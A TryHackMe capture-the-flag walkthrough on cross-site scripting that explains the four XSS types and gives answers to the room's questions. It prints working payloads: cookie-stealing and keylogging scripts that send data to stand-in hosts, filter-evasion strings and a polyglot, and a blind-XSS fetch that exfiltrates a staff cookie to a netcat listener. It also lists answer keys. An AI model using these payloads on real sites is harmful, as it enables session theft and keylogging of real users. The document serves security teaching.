# Intro to Cross-site Scripting

![45 Intro to Cross-site Scripting](../assets/xss.jpg)

- **Room:** https://tryhackme.com/room/xss
- **Difficulty:** Easy
- **Type:** Web Fundamentals — guided XSS lab with a six-level payload playground and a blind XSS practical on a deployed machine (AttackBox or OpenVPN)
- **Creator:** Not stated on the room page
- **Official description:** "Learn how to detect and exploit XSS vulnerabilities, giving you control of other visitors' browsers."

## Learning objectives

- Learn about the different XSS types — reflected, stored, DOM-based, and blind
- Learn how to create XSS payloads, from a simple proof of concept to session stealing, keylogging, and business-logic abuse
- Learn how to modify your payloads to evade filters
- Practise the skills in a hands-on lab: a six-level payload playground and a blind XSS exercise against a support-ticket application

## Tools used

TryHackMe AttackBox or your own machine over OpenVPN, a web browser (Firefox on the AttackBox), Netcat (`nc -nlvp 9001`) as the exfiltration listener, a base64 decoder (`base64 -d` or base64decode.org), and XSS Hunter Express for blind XSS testing

## Diagrams

### The four XSS types — where the payload lives and who runs it

```mermaid
flowchart TD
    A[Attacker crafts\nJavaScript payload] --> B{Where does the\npayload execute?}
    B -->|Echoed in response\nno storage| C[Reflected XSS\nvictim must click\na crafted link]
    B -->|Saved on the server\nruns for every viewer| D[Stored XSS\nblog comment, profile\nor listing]
    B -->|Runs in the browser only\nnever touches the server| E[DOM-based XSS\nwindow.location.hash\nwritten to the page]
    B -->|Stored, but attacker\ncan't see it fire| F[Blind XSS\npayload must call back\nto prove execution]
    C --> G[Victim's browser\nexecutes the script]
    D --> G
    E --> G
    F --> G
    G --> H[Impact: session theft\nkeylogging, redirects\nor actions as the victim]
```

*Diagram: all four types end the same way — JavaScript running in someone else's browser — but they differ in where the payload lives and how it reaches the victim. Diagram created for this writeup.*

### Blind XSS exfiltration — stealing the staff session from a support ticket

```mermaid
flowchart LR
    subgraph Attacker["Attacker (AttackBox)"]
        L[nc -nlvp 9001\nNetcat listener]
        D[base64 -d\ndecode the cookie]
    end
    subgraph Victim["Acme IT Support"]
        T[Support ticket\npayload stored\nin textarea field]
        S[Staff member\nopens the ticket]
        F[fetch to attacker IP\n?cookie=btoa(document.cookie)]
    end
    T --> S
    S --> F
    F --> L
    L --> D
    D --> C[staff-session cookie\n4AB305E55955197693F01D6F8FD2D321]
```

*Diagram: blind XSS is stored XSS you cannot see fire, so the payload must phone home — the staff member's browser fetches your listener with their base64-encoded cookie, and decoding it gives you their session. Diagram created for this writeup.*

## Methodology

Start the machine from the room page and connect with the AttackBox or your own machine over OpenVPN. The first six tasks are teaching material with short questions; the last two are hands-on labs on the deployed machine.

### 1. Introduction — what XSS is

Cross-Site Scripting is an injection attack where malicious JavaScript is injected into a web application and executed by other users. Because it is based on JavaScript, a basic understanding of the language (and of client-server requests and responses) helps, but none of the examples is overly complicated. The room points out that XSS in large applications pays well on bug bounty platforms — the brief lists real reports, including $7,500 for XSS in Steam chat and $2,500 for XSS in HackerOne itself.

**Answer — "What does XSS stand for?": `Cross-Site Scripting`**

### 2. XSS Payloads — intentions and the two questions

A payload is the JavaScript code you want executed on the target's computer. Every payload has two parts: the **intention** (what you want the code to do) and the **modification** (the changes needed to make it execute in that particular spot). The room covers four intentions:

**Proof of Concept** — the simplest payload, just proving you can run JavaScript, usually an alert box:

```html
<script>alert('XSS');</script>
```

**Session Stealing** — login tokens are often kept in cookies, so this payload base64-encodes the victim's cookie and posts it to a server you control, letting you take over their session:

```html
<script>fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));</script>
```

**Key Logger** — everything the victim types is forwarded to your server, which is very damaging on a page that accepts logins or card details:

```html
<script>document.onkeypress = function(e) { fetch('https://hacker.thm/log?key=' + btoa(e.key) );}</script>
```

**Business Logic** — calling a specific function on the page, for example changing the account's email address so you can then reset the password:

```html
<script>user.changeEmail('attacker@hacker.thm');</script>
```

**Answer — "Which document property could contain the user's session token?": `document.cookie`**

**Answer — "Which JavaScript method is often used as a Proof Of Concept?": `alert`**

### 3. Reflected XSS — payload in the request, echoed in the response

Reflected XSS happens when user-supplied data in an HTTP request is included in the webpage source without any validation. The room's example is a site that shows an error message taken from the `error` parameter in the query string and built directly into the page source — the application never checks the contents of that parameter, so an attacker can put JavaScript in it. The attacker then sends victims links (or embeds them in an iframe on another site) containing the payload, and the victim's browser runs it, potentially revealing session or customer information.

To test for it, check every possible point of entry: parameters in the URL query string, the URL file path, and sometimes HTTP headers (although those are unlikely to be exploitable in practice). Once you find data reflected in the application, confirm you can run JavaScript — the exact payload depends on where in the page your code is reflected (covered in the payload-perfecting lab below).

**Answer — "Where in a URL is a good place to test for reflected XSS?": `parameters`**

### 4. Stored XSS — the payload lives on the server

With stored XSS the payload is saved on the web application (in a database, for example) and then runs whenever other users visit the site or page. The room's example is a blog that lets users post comments without checking them for JavaScript: post a comment containing a script and every user who visits the article runs it. The impact is the same set as before — redirecting users, stealing session cookies, or performing actions while acting as the visiting user.

To test for it, probe every point of entry where data is stored and shown back where other users can see it: comments on a blog, user profile information, website listings. A useful trick: developers sometimes rely on client-side limits (for example an age field that expects an integer from a dropdown), so send the request manually with a value the form would never allow and see if malicious input gets stored.

**Answer — "How are stored XSS payloads usually stored on a website?": `database`**

### 5. DOM Based XSS — execution happens in the browser only

DOM stands for **D**ocument **O**bject **M**odel, the programming interface for HTML and XML documents that represents the page so programs can change its structure, style, and content. DOM-based XSS is where the JavaScript execution happens directly in the browser without any new pages being loaded or data submitted to backend code — execution occurs when the website's own JavaScript acts on input or user interaction. The room's example: the site's JavaScript takes the contents of `window.location.hash` and writes them onto the page in the section being viewed, without checking the hash for malicious code.

Testing for it is harder and needs some JavaScript knowledge: read the source code and look for parts that access attacker-controllable variables such as `window.location.x` parameters, then check whether those values are ever written to the page's DOM or passed to unsafe JavaScript methods.

**Answer — "What unsafe JavaScript method is good to look for in source code?": `eval()`**

### 6. Blind XSS — stored, but you can't see it fire

Blind XSS is similar to stored XSS in that your payload gets stored on the website for another user to view — but you can't see the payload working or test it against yourself first. The room's example is a contact form where messages become support tickets that staff view on a private portal: the attacker's JavaScript can call back to the attacker's website, revealing the staff portal URL, the staff member's cookies, and even the contents of the portal page — enough to hijack the staff session.

Because you can't see the result, your payload must have a callback (usually an HTTP request) so you know if and when your code executes. A popular tool for this is **XSS Hunter Express**, which automatically captures cookies, URLs, page contents, and more — although you can also build your own callback in JavaScript.

**Answer — "What tool can you use to test for Blind XSS?": `XSS Hunter Express`**

**Answer — "What type of XSS is very similar to Blind XSS?": `Stored XSS`**

### 7. Perfecting your payload — six levels, six contexts

How your payload gets reflected in the target's code determines the payload you need. Start the machine, open the lab link (`https://LAB_WEB_URL.p.thmlabs.com`), and in every level the aim is the same: execute `alert('THM')`. The payload that works changes because your input lands in a different place each time.

**Level One** — your name is reflected as plain text on the page, so the basic payload works as-is:

```html
<script>alert('THM');</script>
```

**Level Two** — your name is reflected inside the `value` attribute of an input tag, so you must escape the tag first. The `">` closes the value parameter and then closes the input tag:

```html
"><script>alert('THM');</script>
```

**Level Three** — your name is reflected inside a `textarea` tag, escaped the same way but with the closing tag:

```html
</textarea><script>alert('THM');</script>
```

**Level Four** — your name is reflected inside some JavaScript code, so you must escape the existing JavaScript command. The `'` closes the string, `;` ends the current command, and `//` comments out whatever follows:

```javascript
';alert('THM');//
```

**Level Five** — looks like level one, but the word `script` is stripped from your payload by a filter. When a word gets removed from a string, nest it inside itself so the filter's single removal leaves the real word behind:

```html
<sscriptcript>alert('THM');</sscriptcript>
```

After the filter removes the inner `script`, what remains is `<script>alert('THM');</script>`.

**Level Six** — like level two, but the `<` and `>` characters are filtered out, so you can't escape the `IMG` tag that way. Instead, use one of the tag's own attributes — the `onload` event, which runs your code once the image has loaded:

```html
/images/cat.jpg" onload="alert('THM');
```

Completing level six gives you the flag. A **polyglot** — a single string that escapes attributes, tags, and bypasses filters all at once — would have worked on all six levels:

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */onerror=alert('THM') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert('THM')//>\x3e
```

**Answer — "What is the flag you received from level six?": `THM{XSS_MASTER}`**

### 8. Practical Example (Blind XSS) — stealing the staff session from Acme IT Support

Terminate the previous machine and start a fresh one to load the **Acme IT Support** website. Use the AttackBox (the room notes that receiving the callback can be unreliable over your own VM and the VPN). Open the lab link in the AttackBox's Firefox browser, click the **Customers** tab, then **Signup here** to create an account, and open the **Support Tickets** tab — the feature to investigate.

First create a ticket with just the word `test` as subject and content, open it, and view the page source: the text is placed inside a `textarea` tag. Create another ticket with `</textarea>test` and check the source again — you have escaped the textarea. Expand that into a working proof of concept:

```html
</textarea><script>alert('THM');</script>
```

Viewing the ticket now pops the alert. Because staff will also view these tickets, the same hole can run JavaScript in a staff member's browser — so escalate it into cookie theft. First set up a listening server on the AttackBox with Netcat on port 9001:

```bash
nc -nlvp 9001
```

(`-n` avoids DNS resolution of hostnames, `-l` is listen mode, `-v` is verbose, `-p 9001` is the port.) Then build the exfiltration payload, swapping in your AttackBox/VPN IP and port:

```html
</textarea><script>fetch('http://{URL_OR_IP}:9001?cookie=' + btoa(document.cookie) );</script>
```

The `</textarea>` closes the textarea, `fetch()` makes the HTTP request, `btoa()` base64-encodes the victim's cookie so it survives transmission, and `document.cookie` reads the cookie for the Acme IT Support site. Create another ticket with this payload and wait up to a minute: the staff member's browser executes it and a request arrives at your Netcat listener carrying the base64-encoded cookie. Decode it (for example `echo '<base64-string>' | base64 -d`, or base64decode.org) to read the staff session value.

**Answer — "What is the value of the staff-session cookie?": `4AB305E55955197693F01D6F8FD2D321`**

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | What does XSS stand for? | `Cross-Site Scripting` |
| 2 | Which document property could contain the user's session token? | `document.cookie` |
| 3 | Which JavaScript method is often used as a Proof Of Concept? | `alert` |
| 4 | Where in a URL is a good place to test for reflected XSS? | `parameters` |
| 5 | How are stored XSS payloads usually stored on a website? | `database` |
| 6 | What unsafe JavaScript method is good to look for in source code? | `eval()` |
| 7 | What tool can you use to test for Blind XSS? | `XSS Hunter Express` |
| 8 | What type of XSS is very similar to Blind XSS? | `Stored XSS` |
| 9 | What is the flag you received from level six? | `THM{XSS_MASTER}` |
| 10 | What is the value of the staff-session cookie? | `4AB305E55955197693F01D6F8FD2D321` |

Note: all ten answers are confirmed by two independent walkthroughs (Rahul Kumar, Medium, Jul 2023, and Sharon Jebitok, Feb 2025), and the level payloads and the level-six flag are corroborated by a third source (Satvik's THM notes). The staff-session cookie value is the same in both walkthroughs despite being two years apart, which indicates it is a fixed value in the lab rather than a per-instance secret — both sources report `4AB305E55955197693F01D6F8FD2D321`. Two cautions: the room page itself does not state its difficulty or creator (Easy is from TryHackMe's own room listing), and TryHackMe now lists two other similarly named rooms — "XSS" and "XSS Introduction" — with different questions (for example, alert text "Hack" and a "keep-alive" netcat answer). Do not mix their answers into this room: this writeup covers only the classic room at tryhackme.com/room/xss, whose first question is "What does XSS stand for?".

## Key takeaways

- XSS is an injection attack where JavaScript you supply runs in another user's browser — the payload is the same idea in every variant; only where it lives and how it reaches the victim changes.
- Reflected XSS needs the victim to click a crafted link, because the payload travels in the request and is echoed straight back; test URL parameters, the file path, and headers.
- Stored XSS is the most dangerous of the common types because the payload sits on the server and fires for every viewer — comments, profiles, and listings are the places to probe, and client-side input limits are not a defence.
- DOM-based XSS never touches the server: the page's own JavaScript takes attacker-controlled input (like `window.location.hash`) and writes it to the page, so finding it means reading client-side source and watching for sinks like `eval()`.
- Blind XSS is stored XSS you cannot see, so the payload must call back to you — a `fetch()` to your listener with the base64-encoded cookie turns an invisible bug into a stolen session.
- The reflection context decides the payload: bare HTML takes a plain `<script>` tag, an attribute value needs `">` to break out, a textarea needs `</textarea>`, JavaScript code needs `';...;//`, a word filter can be beaten by nesting (`<sscriptcript>`), and a character filter by abusing an event handler (`onload`).
- Session cookies are the usual prize, which is why `document.cookie` matters — and why `HttpOnly`, `Secure`, and `SameSite` cookie flags plus output encoding are the defences that actually blunt XSS.
- A polyglot is a useful fallback when you don't know the context yet, but understanding the context and crafting the minimal payload for it is the skill the room is teaching.

## Sources

- Official room: https://tryhackme.com/room/xss
